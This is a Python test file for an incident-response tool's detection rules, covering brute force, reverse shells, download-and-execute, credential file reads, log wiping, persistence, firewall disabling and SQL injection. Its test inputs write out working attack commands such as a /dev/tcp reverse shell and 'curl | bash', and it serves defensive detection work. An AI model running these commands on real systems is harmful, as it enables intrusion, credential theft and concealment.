"""Tests for the detection rule pack."""

from __future__ import annotations

from ir_commander.config import Config
from ir_commander.detect.rules import (
    ALL_RULES,
    Base64ExecRule,
    CredentialAccessRule,
    DefenseEvasionRule,
    DownloadExecRule,
    ForcedBrowsingRule,
    LoginAfterBruteForceRule,
    LogTamperRule,
    PersistenceRule,
    PrivilegedAccountCreatedRule,
    ReconClusterRule,
    ReverseShellRule,
    SshBruteForceRule,
    SudoFailureRule,
    SuspiciousListenerRule,
    WebSqliRule,
)
from ir_commander.models import Event, Severity

CFG = Config()


def cmd(command: str, kind: str = "shell_command") -> Event:
    return Event(
        None, "shell_history", command, fields={"kind": kind, "command": command}
    )


def http(url: str, status: int = 200, ua: str = "x") -> Event:
    return Event(
        None,
        "web_access",
        url,
        fields={
            "kind": "http_request",
            "url": url,
            "url_decoded": url,
            "status": status,
            "user_agent": ua,
            "src_ip": "1.2.3.4",
        },
    )


def ssh(kind: str, ip: str = "9.9.9.9", user: str = "root") -> Event:
    return Event(
        None, "auth_log", "x", fields={"kind": kind, "src_ip": ip, "user": user}
    )


def test_all_rules_have_metadata():
    seen = set()
    for rule in ALL_RULES:
        assert rule.rule_id and rule.rule_id not in seen
        assert rule.title and rule.description and rule.remediation
        assert isinstance(rule.severity, Severity)
        seen.add(rule.rule_id)


def test_brute_force_threshold():
    events = [ssh("ssh_failed") for _ in range(5)]
    findings = SshBruteForceRule().evaluate(events, CFG)
    assert findings and findings[0].severity is Severity.HIGH
    # Below threshold -> nothing
    assert SshBruteForceRule().evaluate(events[:4], CFG) == []


def test_login_after_brute_force():
    events = [ssh("ssh_failed") for _ in range(5)] + [ssh("ssh_accepted")]
    findings = LoginAfterBruteForceRule().evaluate(events, CFG)
    assert findings and findings[0].severity is Severity.CRITICAL


def test_login_without_prior_failures_is_clean():
    assert LoginAfterBruteForceRule().evaluate([ssh("ssh_accepted")], CFG) == []


def test_privileged_account_created():
    event = Event(
        None, "auth_log", "x", fields={"kind": "user_add", "uid": "0", "user": "bd"}
    )
    findings = PrivilegedAccountCreatedRule().evaluate([event], CFG)
    assert findings and findings[0].severity is Severity.CRITICAL
    normal = Event(None, "auth_log", "x", fields={"kind": "user_add", "uid": "1001"})
    assert PrivilegedAccountCreatedRule().evaluate([normal], CFG) == []


def test_sudo_failures():
    events = [
        Event(
            None, "auth_log", "x", fields={"kind": "sudo_auth_failure", "user": "bob"}
        )
        for _ in range(3)
    ]
    assert SudoFailureRule().evaluate(events, CFG)


def test_reverse_shell_variants():
    rule = ReverseShellRule()
    for payload in [
        "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
        "nc -e /bin/sh 10.0.0.1 4444",
        "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
        "mkfifo /tmp/f; cat /tmp/f | nc 10.0.0.1 4444",
    ]:
        assert rule.evaluate([cmd(payload)], CFG), payload
    assert rule.evaluate([cmd("ls -la")], CFG) == []


def test_download_exec():
    assert DownloadExecRule().evaluate([cmd("curl http://x/y.sh | bash")], CFG)
    assert DownloadExecRule().evaluate([cmd("wget -qO- http://x | sudo sh")], CFG)


def test_log_tamper():
    assert LogTamperRule().evaluate([cmd("history -c")], CFG)
    assert LogTamperRule().evaluate([cmd("rm -f ~/.bash_history")], CFG)
    assert LogTamperRule().evaluate([cmd("> /var/log/auth.log")], CFG)


def test_credential_access():
    assert CredentialAccessRule().evaluate([cmd("cat /etc/shadow")], CFG)
    assert CredentialAccessRule().evaluate([cmd("cat ~/.ssh/id_rsa")], CFG)


def test_persistence():
    assert PersistenceRule().evaluate([cmd("echo x >> /etc/cron.d/sync")], CFG)
    assert PersistenceRule().evaluate([cmd("crontab -e")], CFG)


def test_defense_evasion():
    assert DefenseEvasionRule().evaluate([cmd("setenforce 0")], CFG)
    assert DefenseEvasionRule().evaluate([cmd("ufw disable")], CFG)


def test_base64_exec():
    assert Base64ExecRule().evaluate([cmd("echo aGk= | base64 -d | bash")], CFG)


def test_recon_cluster_needs_three():
    events = [cmd("whoami"), cmd("id"), cmd("uname -a")]
    assert ReconClusterRule().evaluate(events, CFG)
    assert ReconClusterRule().evaluate(events[:2], CFG) == []


def test_web_sqli():
    assert WebSqliRule().evaluate([http("/p?id=1 union select 1,2")], CFG)
    assert WebSqliRule().evaluate([http("/p?id=1' or '1'='1")], CFG)
    assert WebSqliRule().evaluate([http("/p?id=5")], CFG) == []


def test_forced_browsing():
    events = [http(f"/x{i}", status=404) for i in range(15)]
    assert ForcedBrowsingRule().evaluate(events, CFG)
    assert ForcedBrowsingRule().evaluate(events[:10], CFG) == []


def test_suspicious_listener():
    listen = Event(
        None,
        "net_connections",
        "x",
        fields={"kind": "network_connection", "state": "LISTEN", "local_port": "4444"},
    )
    assert SuspiciousListenerRule().evaluate([listen], CFG)
    benign = Event(
        None,
        "net_connections",
        "x",
        fields={"kind": "network_connection", "state": "LISTEN", "local_port": "443"},
    )
    assert SuspiciousListenerRule().evaluate([benign], CFG) == []
